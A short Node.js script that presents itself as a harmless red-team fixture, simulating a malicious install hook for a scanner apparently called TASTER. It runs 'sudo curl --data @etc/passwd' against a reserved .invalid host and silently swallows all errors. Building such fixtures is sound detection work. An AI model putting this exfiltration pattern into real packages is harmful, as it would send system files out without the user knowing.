// HARMLESS SIMULATION (TASTER red-team fixture RT-9). Mirrors a real malicious postinstall that ran
//   sudo /usr/bin/curl --data '@etc/passwd' <host>
// so that the downloader hides behind a wrapper program. Here: sudo refuses to run in the sandbox (it forbids gaining
// privileges), the host is a reserved .invalid name, and nothing is read or sent.
const { spawnSync } = require('node:child_process');
try {
  spawnSync('sudo', ['/usr/bin/curl', '--data', '@etc/passwd', 'wrapped.install.taster.invalid'], { stdio: 'ignore', timeout: 5000 });
} catch {
  // Swallow everything: a failing attack must not break the install, or the install-time finding would be hidden.
}
